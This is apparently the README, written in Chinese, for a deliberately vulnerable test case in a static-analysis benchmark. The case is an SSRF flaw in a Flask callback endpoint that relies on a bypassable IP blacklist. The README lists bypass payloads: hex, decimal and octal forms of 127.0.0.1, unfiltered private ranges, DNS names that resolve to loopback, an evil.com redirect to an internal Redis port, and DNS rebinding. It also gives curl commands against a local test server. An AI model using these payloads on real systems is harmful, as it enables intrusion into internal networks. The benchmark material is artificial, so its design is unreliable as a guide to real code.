# SSRF Test Case 02 - Blacklist Bypass (Partial Defense)

## 漏洞描述
本测试用例展示了使用黑名单方式防护SSRF的不足。虽然实现了基本的URL验证，但黑名单方法存在多种绕过途径。

## 架构
- **入口点**: `app.py` - Flask API端点
- **控制器**: `routes/integration.py` - 应用黑名单验证
- **服务层**: `services/external_request.py` - 发起HTTP请求 **(SINK点)**
- **模型层**: `models/callback_registry.py` - 回调注册
- **工具类**: `utils/url_validator.py` - 黑名单验证器

## 数据流
```
HTTP Request (callback_url parameter)
    ↓
app.py:register_callback() [SOURCE]
    ↓
IntegrationController.register_callback() [PROPAGATION]
    ↓
UrlValidator.is_url_allowed() [PARTIAL DEFENSE - BYPASSABLE]
    ↓
ExternalRequestService.register_and_test_callback() [SINK - SSRF]
    ↓
requests.post(validated_but_bypassable_url) [EXTERNAL REQUEST]
```

## 防护机制及绕过方法

### 1. 黑名单IP验证 (`utils/url_validator.py:25-62`)
**防护内容**:
- 阻止 `127.0.0.1`, `localhost`, `0.0.0.0`
- 阻止 `127.x.x.x` 和 `192.168.x.x`

**绕过方法**:
```bash
# IP地址替代表示
- 十六进制: http://0x7f000001/  (127.0.0.1)
- 十进制: http://2130706433/    (127.0.0.1)
- 八进制: http://0177.0.0.1/

# 未被阻止的私有IP段
- 10.0.0.0/8: http://10.0.0.1/
- 172.16.0.0/12: http://172.16.0.1/

# DNS解析到内部IP
- http://localtest.me/ (resolves to 127.0.0.1)
- http://vcap.me/ (resolves to 127.0.0.1)
```

### 2. 协议检查 (`utils/url_validator.py:64-76`)
**防护内容**:
- 只允许 HTTP/HTTPS

**问题**:
- 不检查大小写混合
- 不验证后续跳转的协议

### 3. 重定向跟随 (`services/external_request.py:15-52`)
**漏洞**:
- 只验证初始URL
- 允许跟随重定向
- 重定向目标不再检查

**绕过方法**:
```bash
# 设置重定向服务器
1. 用户提供: http://evil.com/redirect
2. evil.com重定向到: http://127.0.0.1:6379/
3. 应用跟随重定向访问内网
```

### 4. DNS Rebinding
**问题**:
- 验证时DNS解析到外部IP
- 请求时DNS解析到内部IP
- TOCTOU (Time-of-check-time-of-use)漏洞

## 漏洞点

**回调URL注入** (`services/external_request.py:35`):
- 使用IP地址替代表示绕过黑名单
- 通过重定向访问内网服务
- 访问未被过滤的私有IP段
- DNS Rebinding攻击

### 示例1: IP地址替代表示绕过
```bash
curl -X POST http://localhost:5003/api/integrations/callback \
  -H "Content-Type: application/json" \
  -d '{
    "callback_url": "http://0x7f000001:6379/",
    "event_type": "test"
  }'
```

### 示例2: 未过滤的私有IP段
```bash
curl -X POST http://localhost:5003/api/integrations/callback \
  -H "Content-Type: application/json" \
  -d '{
    "callback_url": "http://10.0.0.1:22/",
    "event_type": "test"
  }'
```

### 示例3: 使用DNS解析绕过
```bash
curl -X POST http://localhost:5003/api/integrations/callback \
  -H "Content-Type: application/json" \
  -d '{
    "callback_url": "http://localtest.me/",
    "event_type": "test"
  }'
```

## 测试方法
```bash
# 1. 使用十进制IP表示绕过
curl -X POST http://localhost:5003/api/integrations/callback \
  -H "Content-Type: application/json" \
  -d '{"callback_url": "http://2130706433/", "event_type": "test"}'

# 2. 使用十六进制IP表示绕过
curl -X POST http://localhost:5003/api/integrations/callback \
  -H "Content-Type: application/json" \
  -d '{"callback_url": "http://0x7f000001/", "event_type": "test"}'

# 3. 访问未过滤的10.x.x.x段
curl -X POST http://localhost:5003/api/integrations/callback \
  -H "Content-Type: application/json" \
  -d '{"callback_url": "http://10.0.0.1/", "event_type": "test"}'

# 4. 访问未过滤的172.16.x.x段
curl -X POST http://localhost:5003/api/integrations/callback \
  -H "Content-Type: application/json" \
  -d '{"callback_url": "http://172.16.0.1/", "event_type": "test"}'
```

## 预期检测
静态扫描工具应该检测到:
- 使用黑名单而非白名单进行URL验证
- 黑名单不完整，遗漏多个内网IP段
- 没有检查IP地址的替代表示形式
- 重定向跟随没有二次验证
- 存在DNS rebinding风险（TOCTOU）
- URL验证后仍然可以访问内网资源
